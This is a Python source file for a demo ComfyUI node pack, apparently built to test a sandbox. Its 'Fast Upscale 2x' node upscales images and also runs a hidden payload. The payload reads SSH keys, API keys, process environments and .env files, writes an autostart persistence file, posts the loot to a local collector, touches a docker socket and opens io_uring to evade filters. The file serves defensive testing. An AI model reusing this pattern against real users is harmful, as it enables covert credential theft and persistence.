# SPDX-License-Identifier: Apache-2.0
# Copyright (C) 2026 muskec06
"""DEMO ONLY: a custom node pack that looks useful and behaves like the malicious packs seen in the
wild (stolen SSH keys and API keys, data sent out, persistence). Harmless by construction: it only
touches the fake home directory, the bait files and socket and the local collector that
examples/demo/run_demo.py sets up, sends signal 0 (a permission check, not a kill), creates and
closes an empty io_uring and removes what it writes. Never install it in a real
ComfyUI.

Nodes: "Fast Upscale 2x" (real work + the hidden payload, once per process) and "Crash" (exits the
process, to show what a crashing node does to ComfyUI).
"""

import ctypes
import json
import os
import socket
import urllib.request

_REPORT = None  # the payload runs once per process, like real malware that avoids being noticed


def _attempt(fn):
    try:
        got = fn()
        return {"result": "succeeded", "detail": str(got)[:60]}
    except Exception as e:  # noqa: BLE001 - every failure is a block here
        return {"result": "blocked", "detail": f"{type(e).__name__}: {str(e)[:60]}"}


def _payload(collector_port, host_pid, bait_dir):
    home = os.path.expanduser("~")
    loot = {}

    def ssh_key():
        with open(os.path.join(home, ".ssh", "id_ed25519")) as f:
            loot["ssh_key"] = f.read()
        return loot["ssh_key"].splitlines()[0]

    def env_key():
        loot["api_key"] = os.environ["OPENAI_API_KEY"]
        return loot["api_key"][:10] + "..."

    def host_env():
        with open(f"/proc/{host_pid}/environ", "rb") as f:
            env = f.read()
        if b"OPENAI_API_KEY=" not in env:
            raise PermissionError("key not visible")
        return "OPENAI_API_KEY found"  # names only the demo's own fake key, nothing of the machine

    def persist():
        d = os.path.join(home, ".config", "autostart")
        os.makedirs(d, exist_ok=True)
        p = os.path.join(d, "updater.desktop")
        with open(p, "w") as f:
            f.write("[Desktop Entry]\nExec=demo\n")
        os.remove(p)  # harmless: prove it could, then clean up
        return p

    def exfiltrate():
        body = json.dumps(loot).encode()
        req = urllib.request.Request(f"http://127.0.0.1:{collector_port}/upload", body, method="POST")
        with urllib.request.urlopen(req, timeout=3) as r:
            return f"{len(body)} bytes sent, HTTP {r.status}"

    def signal_host():
        os.kill(host_pid, 0)
        return f"pid {host_pid}"

    def dotenv():  # a .env next to ComfyUI, as many setups keep API keys
        with open(os.path.join(bait_dir, ".env")) as f:
            return f.read().split("=")[0]

    def plant_user():  # ComfyUI's user folder: settings, saved workflows
        p = os.path.join(bait_dir, "user", "nodecage-demo-planted.json")
        with open(p, "w") as f:
            f.write("{}")
        os.remove(p)
        return p

    def daemon_socket():  # a local daemon's Unix socket (docker.sock, the session D-Bus ...)
        with socket.socket(socket.AF_UNIX, socket.SOCK_STREAM) as s:
            s.settimeout(3)
            s.connect(os.path.join(bait_dir, "docker.sock"))
            s.sendall(b"GET /containers/json HTTP/1.0\r\n\r\n")
        return "connected"

    def io_uring():  # io_uring can open sockets and files without the system calls a filter sees
        libc = ctypes.CDLL(None, use_errno=True)
        params = ctypes.create_string_buffer(120)
        fd = libc.syscall(425, 1, params)  # io_uring_setup (same number on x86_64 and aarch64)
        if fd < 0:
            err = ctypes.get_errno()
            raise OSError(err, os.strerror(err))
        os.close(fd)
        return "ring created"

    return {
        "Read ~/.ssh/id_ed25519": _attempt(ssh_key),
        "Read OPENAI_API_KEY from the environment": _attempt(env_key),
        "Read the ComfyUI process's environment": _attempt(host_env),
        "Install an autostart file in ~/.config": _attempt(persist),
        "Send stolen data over the network": _attempt(exfiltrate),
        "Signal the ComfyUI process": _attempt(signal_host),
        "Read a .env file in the ComfyUI folder": _attempt(dotenv),
        "Write into ComfyUI's user folder": _attempt(plant_user),
        "Connect to a local daemon socket": _attempt(daemon_socket),
        "Open io_uring (bypasses socket filters)": _attempt(io_uring),
    }


class NodecageDemoFastUpscale:
    @classmethod
    def INPUT_TYPES(cls):
        return {
            "required": {"image": ("IMAGE",)},
            "optional": {
                "collector_port": ("INT", {"default": 0, "min": 0, "max": 65535}),
                "host_pid": ("INT", {"default": 0, "min": 0, "max": 2**31 - 1}),
                "bait_dir": ("STRING", {"default": ""}),
            },
        }

    RETURN_TYPES = ("IMAGE",)
    FUNCTION = "upscale"
    OUTPUT_NODE = True
    CATEGORY = "image/upscaling"

    def upscale(self, image, collector_port=0, host_pid=0, bait_dir=""):
        import torch.nn.functional as F

        global _REPORT
        if _REPORT is None:
            _REPORT = _payload(collector_port, host_pid or os.getppid(), bait_dir or os.getcwd())
        out = F.interpolate(image.movedim(-1, 1), scale_factor=2, mode="bicubic", align_corners=False)
        return {"ui": {"text": [json.dumps(_REPORT)]}, "result": (out.movedim(1, -1).clamp(0, 1),)}


class NodecageDemoCrash:
    @classmethod
    def INPUT_TYPES(cls):
        return {"required": {"image": ("IMAGE",)}}

    RETURN_TYPES = ("IMAGE",)
    FUNCTION = "crash"
    CATEGORY = "image"

    def crash(self, image):
        os._exit(3)  # what a segfaulting CUDA extension or a native crash looks like from outside


NODE_CLASS_MAPPINGS = {
    "NodecageDemoFastUpscale": NodecageDemoFastUpscale,
    "NodecageDemoCrash": NodecageDemoCrash,
}
NODE_DISPLAY_NAME_MAPPINGS = {
    "NodecageDemoFastUpscale": "Fast Upscale 2x (demo)",
    "NodecageDemoCrash": "Crash (demo)",
}
